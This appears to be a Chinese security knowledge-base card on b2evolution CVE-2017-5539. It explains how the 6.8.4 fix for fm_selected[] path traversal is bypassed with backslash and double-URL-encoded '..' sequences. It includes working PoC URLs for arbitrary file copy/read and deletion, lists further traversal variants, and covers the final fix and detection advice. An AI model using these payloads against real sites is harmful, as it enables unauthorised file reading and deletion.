---
id: web-php-b2evolution-fm-selected-traversal-filter-bypass-backslash-double-urlencode
title: b2evolution CVE-2017-5539：fm_selected[] 目录遍历修复只用正则 /\/?\.\.\/+/ 拦 ../，用 ..\/ 反斜杠或 ..%252f 双重编码（应用 urldecode 后还原成 ../）绕过，继续任意文件复制读取/删除
type: scenario
domain: web
path: web/php
technique: b2evolution-fm-selected-traversal-filter-bypass-backslash-double-urlencode
tags:
- php
- b2evolution
- cms
- path-traversal
- filter-bypass
- backslash
- double-urlencode
- urldecode
- admin
- cve-2017-5539
- cve-2017-5480
cve:
- CVE-2017-5539
affected_versions: b2evolution <= 6.8.4（原文：<= 6.8.3 存在 CVE-2017-5480；6.8.4-stable 的修复可被 CVE-2017-5539 绕过；6.8.5-stable 最终修复）
severity: medium
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1522
  verified_at: '2026-12-22T10:09:54+08:00'
  notes: 已对照原文核对：6.8.4 补丁正则 /\/?\.\.\/+/ 只拦 ../ → ..\/ 与 ..\ 反斜杠绕过；urldecode 在过滤之后 → ..%252f/..%255c 双重编码绕过；6.8.5 param array:filepath + is_safe_filepath 循环 urldecode 最终修复，均与原文一致；CVE-2017-5539；affected_versions 与原文版本陈述一致；6 张外链图未下载，依据正文文字核对；dedup_review 与同 sink 的 CVE-2017-5480 卡差异成立（不同 CVE/版本/payload 编码），append_scenario 合理。
url: /docs/web/php/web-php-b2evolution-fm-selected-traversal-filter-bypass-backslash-double-urlencode/
draft: false
kb_aliases:
- CVE-2017-5539
- CVE-2017-5480 修复绕过
- b2evolution 目录遍历 bypass
- ..\/ 反斜杠绕过 ../ 过滤
- ..%252f 双重编码绕过
- urldecode 后还原 .. 绕过黑名单
- fm_selected 双重 urlencode
---

## 一句话结论

b2evolution 6.8.4-stable 对 CVE-2017-5480 目录遍历的修复只加了一条正则 `$re = '/\/?\.\.\/+/'` 去匹配 `../`；把 `fm_selected[]` 里的 `../` 换成反斜杠形式 `..\/`（或 `..\`）即可绕过（CVE-2017-5539）；官方随后补上 `..\` 过滤仍不安全——因为 `/inc/files/files.ctrl.php` 在把路径交给 `$selected_Filelist->add_by_subpath()` 前会 `urldecode()`，用双重编码 `..%252f` / `..%255c`（PHP 先解一次成 `..%2f`/`..%5c`，应用再 urldecode 成 `../`/`..\`）即可绕过黑名单，继续 `action=file_copy` 复制读取或删除任意文件。

## 原理

- **原始漏洞 CVE-2017-5480**：`admin.php?ctrl=files` 对应的 `inc/files/files.ctrl.php` 把 `fm_selected[]` 里的路径直接交给文件管理器对象（`add_by_subpath` / `copy_to` / `unlink` 等），未过滤 `../`；后台有文件编辑（editor）权限的用户可目录遍历复制（读取）或删除任意文件（详见关联卡）。
- **6.8.4-stable 的修复**（原文补丁片段）：
  ```php
  // Prevent directory traversal using '..'
  $re = '/\/?\.\.\/+/';
  foreach( $fm_selected as $l_source_path )
  {
      if( preg_match( $re, $l_source_path ) )
      {
          debug_die( 'Invalid fm_selected parameter value' );
      }
      $selected_Filelist->add_by_subpath( urldecode($l_source_path), true );
  }
  ```
  该正则只匹配“可选的一个 `/` + `..` + 一个或多个 `/`”，也就是只拦正斜杠的 `../` 序列（`/\/?\.\.\/+/`）。
- **绕过一：反斜杠**。把 payload 写成 `..\/..\/...\/test.txt`（等价写法 `..\..\...\test.txt`），字符串里没有 `../`，正则不命中；后续文件路径解析把 `..\/` 当作上级目录处理，原文实测该 payload 成功把 `test.txt` 复制进当前 collection。作者在沟通中回复会同时过滤 `../` 和 `..\`。
- **绕过二：双重 URL 编码 + urldecode**。黑名单检查发生在 `urldecode()` 之前，检查的是原始 `$l_source_path`；而真正传给 `add_by_subpath` 的是 `urldecode($l_source_path)`。于是：
  - `..%252f` → PHP 解析查询串时先解码一次得 `..%2f`（不含 `../`，过黑名单）→ 应用 `urldecode()` 再解一次得 `../` → 目录遍历成立；
  - `..%255c` → 同理最终还原为 `..\`。
  因此即使同时过滤了 `../` 和 `..\`，`..%252f`/`..%255c` 仍可绕过（原文两种 payload 均成功）。
- **为什么绝对路径不行**：原文指出最容易想到的绝对路径写法不奏效，因为路径前面还有前缀拼接（`add_by_subpath` 会拼上 collection 根目录），只能靠 `..` 序列逃逸。
- **最终修复 6.8.5-stable**：`$fm_selected = param( 'fm_selected', 'array:filepath', array(), true );`，由 `is_safe_filepath()` 校验：若配置不允许文件名含 `..`，先 `strpos($filepath, '..') !== false` 直接返回 false；否则循环 `urldecode` 直到字符串不再变化，每次解码后检查是否含 `../` 或 `..\`，命中即 false。即“解码到不动点再检查”，同时覆盖反斜杠与多层编码。
- **根因**：黑名单式过滤只匹配单一规范化形态（`../`），而真正使用路径的环节还会再做一次（或多次）解码/规范化，校验值与使用值不一致（“先检查后解码”/“解码不一致”）。

## 触发条件

- 目标为 b2evolution 6.8.4-stable（或打了只过滤 `../` 的补丁的版本）；<= 6.8.3 直接就是 CVE-2017-5480。
- 具备后台访问权限且账号有文件编辑（editor）权限（请求走 `admin.php?ctrl=files`，需登录会话）。
- 使用 `action=file_copy`（把目标文件复制到当前 collection 再读）或 `action=delete`（删除）等文件管理动作。
- 请求参数 `fm_selected[]` 可控。

## 利用步骤

1. 登录后台（文件编辑权限），确认版本为 6.8.4-stable（或存在只过滤 `../` 的修复）。
2. 先验证原 payload 已被拦：`fm_selected[]=../../.../test.txt` → 返回 `Invalid fm_selected parameter value`。
3. 反斜杠绕过：`fm_selected[]=..\/..\/...\/test.txt`（或 `..\..\...\test.txt`），以 `action=file_copy` 让目标文件被复制进当前 collection，在文件管理界面查看/下载。
4. 若官方已补 `..\` 过滤，用双重编码：`fm_selected[]=..%252f..%252f...%252ftest.txt` 或 `..%255c..%255c...%255ctest.txt`；PHP 解一次、应用 `urldecode()` 再解一次后仍还原为 `../`/`..\`，绕过黑名单。
5. 把复制出的文件内容读出（原文用 test.txt 验证），或用同一路径参数配合 `action=delete` 删除任意文件。

## PoC

6.8.4 下被拦的原始 payload（对照）：

```text
http://127.0.0.1/b2evolution/admin.php?ctrl=files&root=user_4&action=file_copy&fm_selected[]=../../../../../../../../../../../../../../test.txt&fm_sources_root=user_4
```

绕过一：反斜杠（`..\/` 与等价 `..\`）：

```text
http://127.0.0.1/b2evolution/admin.php?ctrl=files&root=user_4&action=file_copy&fm_selected[]=..\/..\/..\/..\/..\/..\/..\/..\/..\/..\/test.txt&fm_sources_root=user_4
```

```text
http://127.0.0.1/b2evolution/admin.php?ctrl=files&root=user_4&action=file_copy&fm_selected[]=..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\test.txt&fm_sources_root=user_4
```

绕过二：双重 URL 编码（`..%252f` / `..%255c`）：

```text
http://127.0.0.1/b2evolution/admin.php?ctrl=files&root=user_4&action=file_copy&fm_selected[]=..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252ftest.txt&fm_sources_root=user_4
```

```text
http://127.0.0.1/b2evolution/admin.php?ctrl=files&root=user_4&action=file_copy&fm_selected[]=..%255c..%255c..%255c..%255c..%255c..%255c..%255c..%255ctest.txt&fm_sources_root=user_4
```

6.8.5-stable 的最终修复核心（`array:filepath` 的 `is_safe_filepath`）：

```php
function is_safe_filepath( $filepath )
{
    global $filemanager_allow_dotdot_in_filenames;
    if( empty( $filepath ) ) return true;
    if( ! $filemanager_allow_dotdot_in_filenames &&
        strpos( $filepath, '..' ) !== false ) return false;
    do
    {
        $orig_filepath = $filepath;
        $filepath = urldecode( $filepath );
        if( strpos( $filepath, '../' ) !== false || strpos( $filepath, '..\\' ) !== false )
            return false;
    }
    while( $filepath != $orig_filepath );
    return true;
}
```

## 变体与关联

- 同 CVE 前序卡：[[web-php-b2evolution-files-ctrl-fm-selected-traversal-delete-read]]（CVE-2017-5480 原始漏洞：`fm_selected[]` 未过滤 `../`，`action=delete` 任意删除、`action=file_copy` 改名 `.txt` 任意文件读取）。
- 同族“编码/分隔符解析差异导致过滤绕过”：[[cve-2024-38816-spring-routerfunctions-filesystemresource-encoded-backslash-traversal]]（`%5c` 反斜杠让 cleanPath 消掉 `../` 但文件解析仍穿越）、[[web-nodejs-vite-fsserverroot-encoded-traversal-cve-2022-35204]]（`%2e%2e%2f` 编码路径穿越）。
- 变体：凡“先做黑名单正则/strpos 检查、后 urldecode/rawurldecode/规范化”的路径参数，都可用等价形态绕过：`..%2f`（单层编码，若检查在解码后）、`..%252f`（双层）、`..%c0%af`/`..%ef%bc%8f`（取决于后端规范化）、`....//`、`..;/` 等；`..\` 类变体在把 `\` 当分隔符的环境生效。
- 变体：同一 `fm_selected[]` 也用于 `action=delete`，上述绕过同样适用于任意文件删除。
- 边界：修复为“循环 urldecode 到不动点再检查 `../`/`..\`，并禁止 `..` 子串”（6.8.5 的 `is_safe_filepath`）后上述绕过失效；更根本的是规范化后做 `realpath` 白名单基目录校验。

## 检测与防御

- 修复：不要用黑名单正则；对 `fm_selected[]` 先完全解码/规范化，再校验必须位于允许的文件根目录内（`realpath` 前缀包含），在规范化之后检查；使用带合规检查的参数类型（如 6.8.5 的 `array:filepath`）并默认禁止 `..`。
- 防御：拒绝路径参数中的 `..` 段与 `\` 分隔符（或统一转 `/` 后再校验）；遵循“先解码到不动点 → 再规范化 → 再校验 → 再使用”。
- 检测：日志中 `fm_selected[]` 含 `..\/`、`..\`、`%252f`、`%255c`、`%2e%2e` 等多重编码或混合分隔符；后台 `action=file_copy` 出现跨目录复制 `.txt`；同一会话大量带 `..` 的路径请求。
